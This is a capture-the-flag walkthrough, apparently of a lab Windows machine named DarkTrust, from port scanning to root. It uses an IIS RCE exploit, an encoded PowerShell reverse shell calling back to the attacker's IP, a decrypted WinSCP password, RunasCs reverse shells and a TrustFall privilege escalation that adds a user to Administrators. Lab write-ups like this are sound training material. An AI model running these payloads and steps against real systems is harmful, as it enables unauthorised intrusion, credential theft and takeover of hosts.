# Enumeration
## Open ports
```python
❯❯❯ nmap -p- --min-rate=2000 -sT -Pn 10.129.2.111 -vv

Nmap scan report for 10.129.2.111
Host is up, received user-set (0.012s latency).
Scanned at 2026-12-14 16:50:47 GMT for 65s
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE       REASON
443/tcp  open  https         syn-ack
3389/tcp open  ms-wbt-server syn-ack

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 66.21 seconds
```

## Nmap
```python
❯❯❯ nmap -p 443,3389 -A --min-rate=2000 -sT -Pn 10.129.2.111
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-14 16:52 +0000
Nmap scan report for 10.129.2.111
Host is up (0.012s latency).

PORT     STATE SERVICE       VERSION
443/tcp  open  ssl/https?
| tls-alpn: 
|   h2
|_  http/1.1
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
| Not valid before: 2026-12-10T05:40:49
|_Not valid after:  2126-12-10T05:50:44
|_ssl-date: TLS randomness does not represent time
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DarkTrust
| Not valid before: 2026-12-08T15:20:03
|_Not valid after:  2027-06-09T15:20:03
| rdp-ntlm-info: 
|   Target_Name: DARKTRUST
|   NetBIOS_Domain_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Domain_Name: DarkTrust
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-14T16:53:13+00:00
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running (JUST GUESSING): Microsoft Windows 2022|11|2012|2016 (88%)
OS CPE: cpe:/o:microsoft:windows_server_2022 cpe:/o:microsoft:windows_11 cpe:/o:microsoft:windows_server_2012:r2 cpe:/o:microsoft:windows_server_2016
Aggressive OS guesses: Microsoft Windows Server 2022 (88%), Microsoft Windows 11 24H2 (85%), Microsoft Windows Server 2012 R2 (85%), Microsoft Windows Server 2016 (85%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

# HTTPS (443)

![](Pasted%20image%2020261214165558.png)

![](Pasted%20image%2020261214165617.png)

The landing page reveals some potential users

# NemesIIS (CVE-2026-142748)

https://www.slcyber.io/research/nemesiis-writeup

https://github.com/l3tchupkt/NemesIIS-CVE-2026-142748

```python
❯❯❯ python3 NemesIIS-CVE-2026-142748.py check --target https://10.129.2.111/
==============================================================
  NemesIIS - CVE-2026-142748 Exploit
  IIS + ASP.NET Framework unauthenticated RCE
  by github.com/l3tchupkt
==============================================================
[!] Authorized testing only. You are solely responsible for any
[!] legal consequences of misuse.

[*] target   : https://10.129.2.111/
[*] technique: universal
[*] token    : f10ab5a2b7164e18892530d81407b361
[*] Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c/default.aspx -> HTTP/1.1 404 Not Found
[*] Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3/default.aspx -> HTTP/1.1 200 OK
/home/kali/htb/darktrust/NemesIIS-CVE-2026-142748/NemesIIS-CVE-2026-142748.py:611: DeprecationWarning: 'maxsplit' is passed as positional argument
  name = re.split(r"[\s<>&\"']", name, 1)[0]
[+] VULNERABLE  hostname=DARKTRUST
```

Looks like it is vulnerable

```python
❯❯❯ python3 NemesIIS-CVE-2026-142748.py exec --target https://10.129.2.111/ --cmd "whoami /all"
==============================================================
  NemesIIS - CVE-2026-142748 Exploit
  IIS + ASP.NET Framework unauthenticated RCE
  by github.com/l3tchupkt
==============================================================
[!] Authorized testing only. You are solely responsible for any
[!] legal consequences of misuse.

[*] target : https://10.129.2.111/
[*] command: whoami /all

USER INFORMATION
----------------

User Name         SID                                          
================= =============================================
darktrust\svc_web S-1-5-21-1152179935-589108180-1989892463-1000


GROUP INFORMATION
-----------------

Group Name                             Type             SID                                                           Attributes                                        
====================================== ================ ============================================================= ==================================================
Everyone                               Well-known group S-1-1-0                                                       Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545                                                  Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\BATCH                     Well-known group S-1-5-3                                                       Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1                                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11                                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15                                                      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113                                                     Mandatory group, Enabled by default, Enabled group
BUILTIN\IIS_IUSRS                      Alias            S-1-5-32-568                                                  Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0                                                       Mandatory group, Enabled by default, Enabled group
IIS APPPOOL\DefaultAppPool             Well-known group S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10                                                   Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192                                                                                                     


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State   
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```

I can now use the RCE part of this exploit code to get remote code execution

Its running as `svc_web`

```python
❯❯❯ penelope -p 443 
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 192.168.86.128 • 10.10.14.183
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
```

Ill start a listener on my machine

```python
❯❯❯ python3 NemesIIS-CVE-2026-142748.py exec --target https://10.129.2.111/ --cmd 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMQA4ADMAIgAsADQANAAzACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA=='
==============================================================
  NemesIIS - CVE-2026-142748 Exploit
  IIS + ASP.NET Framework unauthenticated RCE
  by github.com/l3tchupkt
==============================================================
[!] Authorized testing only. You are solely responsible for any
[!] legal consequences of misuse.

[*] target : https://10.129.2.111/
[*] command: powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMQA4ADMAIgAsADQANAAzACkAOwAkAHMAdAByAGUAYQBtACAAPQAgACQAYwBsAGkAZQBuAHQALgBHAGUAdABTAHQAcgBlAGEAbQAoACkAOwBbAGIAeQB0AGUAWwBdAF0AJABiAHkAdABlAHMAIAA9ACAAMAAuAC4ANgA1ADUAMwA1AHwAJQB7ADAAfQA7AHcAaABpAGwAZQAoACgAJABpACAAPQAgACQAcwB0AHIAZQBhAG0ALgBSAGUAYQBkACgAJABiAHkAdABlAHMALAAgADAALAAgACQAYgB5AHQAZQBzAC4ATABlAG4AZwB0AGgAKQApACAALQBuAGUAIAAwACkAewA7ACQAZABhAHQAYQAgAD0AIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAAtAFQAeQBwAGUATgBhAG0AZQAgAFMAeQBzAHQAZQBtAC4AVABlAHgAdAAuAEEAUwBDAEkASQBFAG4AYwBvAGQAaQBuAGcAKQAuAEcAZQB0AFMAdAByAGkAbgBnACgAJABiAHkAdABlAHMALAAwACwAIAAkAGkAKQA7ACQAcwBlAG4AZABiAGEAYwBrACAAPQAgACgAaQBlAHgAIAAkAGQAYQB0AGEAIAAyAD4AJgAxACAAfAAgAE8AdQB0AC0AUwB0AHIAaQBuAGcAIAApADsAJABzAGUAbgBkAGIAYQBjAGsAMgAgAD0AIAAkAHMAZQBuAGQAYgBhAGMAawAgACsAIAAiAFAAUwAgACIAIAArACAAKABwAHcAZAApAC4AUABhAHQAaAAgACsAIAAiAD4AIAAiADsAJABzAGUAbgBkAGIAeQB0AGUAIAA9ACAAKABbAHQAZQB4AHQALgBlAG4AYwBvAGQAaQBuAGcAXQA6ADoAQQBTAEMASQBJACkALgBHAGUAdABCAHkAdABlAHMAKAAkAHMAZQBuAGQAYgBhAGMAawAyACkAOwAkAHMAdAByAGUAYQBtAC4AVwByAGkAdABlACgAJABzAGUAbgBkAGIAeQB0AGUALAAwACwAJABzAGUAbgBkAGIAeQB0AGUALgBMAGUAbgBnAHQAaAApADsAJABzAHQAcgBlAGEAbQAuAEYAbAB1AHMAaAAoACkAfQA7ACQAYwBsAGkAZQBuAHQALgBDAGwAbwBzAGUAKAApAA==
[-] command executed but output wasn't read back (spawn=HTTP/1.1 404 Not Found)
[-] %TEMP% may be unwritable, the app pool may be recycling, or an EDR blocked the command line.
```

Ill grab a powershell reverse shell from `revshells.com`

```python
❯❯❯ penelope -p 443 
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 192.168.86.128 • 10.10.14.183
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => DARKTRUST 10.129.2.111 Microsoft_Windows_Server_2025_Datacenter-x64-based_PC 👤 darktrust\svc_web 😍️ Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/kali/.penelope/sessions/DARKTRUST~10.129.2.111-Microsoft_Windows_Server_2025_Datacenter-x64-based_PC/2026_12_14-17_20_34-310.log
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
PS C:\Windows\System32\inetsrv> whoami
darktrust\svc_web
PS C:\Windows\System32\inetsrv>
```

I now have a shell as this user

# Enumeration of the file system

```python
PS C:\Users> dir


    Directory: C:\Users


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
d-----         12/9/2026   5:11 AM                .NET v4.5                                                            
d-----         12/9/2026   5:11 AM                .NET v4.5 Classic                                                    
d-----         3/23/2025   8:38 PM                Administrator                                                        
d-r---         12/9/2026   9:50 PM                Public                                                               
d-----         12/9/2026   7:49 AM                sarah                                                                
d-----         12/9/2026   7:50 AM                svc_web                                                              


PS C:\Users> 
```

These are the users on the system

There is nothing interesting in the `svc_web` home dir

```python
PS C:\Program Files\WinSCP> [System.Diagnostics.FileVersionInfo]::GetVersionInfo("C:\Program Files\WinSCP\WinSCP.exe").FileVersion
6.7.1.17902
PS C:\Program Files\WinSCP> 
```

There is a `winscp` install in `Program Files`

# Access as `sarah`

```python
PS C:\Program Files\WinSCP> type WinSCP.ini
[Configuration]
JumpList=sarah@dc.darktrust.htb

[Sessions\sarah@dc.darktrust.htb]
HostName=dc.darktrust.htb
UserName=sarah
Password=A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53
```

At the top of the `.ini` file there is an encrypted password

```python
❯❯❯ WinSCPPasswdExtractor --path ./winscp.ini 

 __          ___        _____  _____ _____  _____                          _ ______      _                  _             
 \ \        / (_)      / ____|/ ____|  __ \|  __ \                        | |  ____|    | |                | |            
  \ \  /\  / / _ _ __ | (___ | |    | |__) | |__) |_ _ ___ _____      ____| | |__  __  _| |_ _ __ __ _  ___| |_ ___  _ __ 
   \ \/  \/ / | | '_ \ \___ \| |    |  ___/|  ___/ _` / __/ __\ \ /\ / / _` |  __| \ \/ / __| '__/ _` |/ __| __/ _ \| '__|
    \  /\  /  | | | | |____) | |____| |    | |  | (_| \__ \__ \\ V  V / (_| | |____ >  <| |_| | | (_| | (__| || (_) | |   
     \/  \/   |_|_| |_|_____/ \_____|_|    |_|   \__,_|___/___/ \_/\_/ \__,_|______/_/\_\\__|_|  \__,_|\___|\__\___/|_|   
                                                                                                                                                                                                                                                                                           
                        Extract WinSCP Credentials from any Windows System or winscp config file
                                                    Made by NeffIsBack
                                                      Version: 1.3.0

Looking for WinSCP creds in ./winscp.ini...
WinSCP.ini file found in ./winscp.ini. Extracting Credentials...
[=======WinSCP.ini=======]
=====Sessions\sarah@dc.darktrust.htb=====
HostName: dc.darktrust.htb
PortNumber: NO_PORT_FOUND
UserName: sarah
Password: eHZGymcLkQnN7!
PublicKeyFile: NO_PUBLIC_KEY
```

Ill use this tool, simply by installing it with pipx and decoding the password

These creds work on rdp

```python
❯❯❯ nxc rdp 10.129.2.111 -u sarah -p 'eHZGymcLkQnN7!'     
RDP         10.129.2.111    3389   DARKTRUST        [*] Windows 11 / Server 2025 Build 26100 (name:DARKTRUST) (domain:DarkTrust) (nla:False)
RDP         10.129.2.111    3389   DARKTRUST        [+] DarkTrust\sarah:eHZGymcLkQnN7! (Pwn3d!)
```

But RDP is very slow in my VM, so instead ill use runascs to get RCE as `sarah`

https://github.com/antonioCoco/RunasCs

```python
❯❯❯ python3 -m http.server 80                       
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

Ill start a web server on my machine

```python
PS C:\Temp> wget http://10.10.14.183/RunasCs.exe -o RunasCs.exe
```

Then ill download it from my webserver

```python
PS C:\Temp> .\RunasCs.exe sarah eHZGymcLkQnN7! "cmd /c whoami"

darktrust\sarah
PS C:\Temp> 
```

Now using the creds i have RCE as `sarah`

```python
❯❯❯ penelope -p 1338         
[+] Listening for reverse shells on 0.0.0.0:1338 -> 127.0.0.1 • 192.168.86.128 • 10.10.14.183
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
```

```python
PS C:\Temp> .\RunasCs.exe sarah eHZGymcLkQnN7! powershell.exe -r 10.10.14.183:1338

[+] Running in session 0 with process function CreateProcessWithLogonW()
[+] Using Station\Desktop: Service-0x0-c45f5$\Default
[+] Async process 'C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe' with pid 1388 created in background.
PS C:\Temp>
```

First ill start another listener, then ill use the built in reverse shell function in runascs to send a shell back to my listener

```python
❯❯❯ penelope -p 1338         
[+] Listening for reverse shells on 0.0.0.0:1338 -> 127.0.0.1 • 192.168.86.128 • 10.10.14.183
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] =>  10.129.2.111 WINDOWS 👤 darktrust\sarah 😍️ Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/kali/.penelope/sessions/10.129.2.111-WINDOWS/2026_12_14-17_47_25-547.log
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
PS C:\WINDOWS\system32> whoami
whoami
darktrust\sarah
PS C:\WINDOWS\system32> 
```

I now have access as this user

# TrustFall (CVE-2026-88235)

https://github.com/wa6n3r/CVE-2026-88235/releases

```python
PS C:\ProgramData> wget http://10.10.14.183/TrustFall.exe -o TrustFall.exe

PS C:\ProgramData> wget http://10.10.14.183/payload.dll -o payload.dll
```

Ill download both these files from the releases page then use a python web server to put them on the target

```python
PS C:\ProgramData> .\TrustFall.exe run --payload payload.dll --add-admin
.\TrustFall.exe run --payload payload.dll --add-admin
[*] payload: C:\ProgramData\payload.dll (amd64)
[!] build 26100.33296 is not in the affected table; continuing
[*] nonce:  8beb1414-0d63-4fa3-8ee3-73afeb3bd529
[*] target: C:\WINDOWS\system32\phoneinfo.dll
[*] action dir: C:\ProgramData\TrustFall
[*] action: add DARKTRUST\sarah to Administrators
[*] deploying phoneinfo.dll through TrustedInstaller...
[+] planted: C:\WINDOWS\system32\phoneinfo.dll
[*] WER report queued: C:\ProgramData\Microsoft\Windows\WER\ReportQueue\Kernel_c0000000_A_B_C-C-D-E-8beb1414-0d63-4fa3-8ee3-73afeb3bd529
[*] QueueReporting triggered (exit 0)
[*] waiting up to 60 s for the SYSTEM proof file...

[+] SYSTEM execution confirmed: C:\ProgramData\TrustFall\proof.txt
TrustFall - CVE-2026-88235
nonce=8beb1414-0d63-4fa3-8ee3-73afeb3bd529
account=NT AUTHORITY\SYSTEM
sid=S-1-5-18
integrity=S-1-16-16384
pid=2444
time=2026-12-14T10:06:44
[+] action.cmd completed; log: C:\ProgramData\TrustFall\action.log
PS C:\ProgramData> 
```

Ill use this `--add-admin` option to make my current user an admin

```python
❯❯❯ penelope -p 1339         
[+] Listening for reverse shells on 0.0.0.0:1339 -> 127.0.0.1 • 192.168.86.128 • 10.10.14.183
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
```

```python
PS C:\Temp> .\RunasCs.exe sarah eHZGymcLkQnN7! powershell.exe -r 10.10.14.183:1339

[+] Running in session 0 with process function CreateProcessWithLogonW()
[+] Using Station\Desktop: Service-0x0-c45f5$\Default
[+] Async process 'C:\WINDOWS\System32\WindowsPowerShell\v1.0\powershell.exe' with pid 5000 created in background.
PS C:\Temp> 
```

```python
❯❯❯ penelope -p 1339         
[+] Listening for reverse shells on 0.0.0.0:1339 -> 127.0.0.1 • 192.168.86.128 • 10.10.14.183
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => DARKTRUST 10.129.2.111 Microsoft_Windows_Server_2025_Datacenter-x64-based_PC 👤 darktrust\sarah 😍️ Session ID <1>
[+] Added readline support...
[+] Interacting with session [1] • Readline • Menu key Ctrl-D ⇐
[+] Session log: /home/kali/.penelope/sessions/DARKTRUST~10.129.2.111-Microsoft_Windows_Server_2025_Datacenter-x64-based_PC/2026_12_14-18_10_55-555.log
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
PS C:\WINDOWS\system32> whoami
whoami
darktrust\sarah
PS C:\WINDOWS\system32> whoami /priv
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State   
========================================= ================================================================== ========
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled
SeSystemProfilePrivilege                  Profile system performance                                         Disabled
SeSystemtimePrivilege                     Change the system time                                             Disabled
SeProfileSingleProcessPrivilege           Profile single process                                             Disabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Disabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Disabled
SeBackupPrivilege                         Back up files and directories                                      Disabled
SeRestorePrivilege                        Restore files and directories                                      Disabled
SeShutdownPrivilege                       Shut down the system                                               Disabled
SeDebugPrivilege                          Debug programs                                                     Enabled 
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Disabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled 
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Disabled
SeUndockPrivilege                         Remove computer from docking station                               Disabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Disabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled 
SeCreateGlobalPrivilege                   Create global objects                                              Enabled 
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Disabled
SeTimeZonePrivilege                       Change the time zone                                               Disabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Disabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Disabled
PS C:\WINDOWS\system32> 
```

First ill start another listener on port 1339

Then ill send another connection from RunasCs to get another shell (my current shell as `sarah` wont inherit the admin privs since its already active so i need to spawn another)

```python
PS C:\WINDOWS\system32> net user sarah
net user sarah
User name                    sarah
Full Name                    
Comment                      
User's comment               
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            12/9/2026 7:18:12 AM
Password expires             Never
Password changeable          12/9/2026 7:18:12 AM
Password required            No
User may change password     Yes

Workstations allowed         All
Logon script                 
User profile                 
Home directory               
Last logon                   12/14/2026 10:10:48 AM

Logon hours allowed          All

Local Group Memberships      *Administrators       *Remote Desktop Users 
Global Group memberships     *None                 
The command completed successfully.

PS C:\WINDOWS\system32> 
```

The above command shows the user is now in administrators

```python
PS C:\users\administrator\desktop> dir
dir


    Directory: C:\users\administrator\desktop


Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-ar---        12/14/2026   8:48 AM             34 root.txt                                                             


PS C:\users\administrator\desktop>
```

Then i can get the root flag



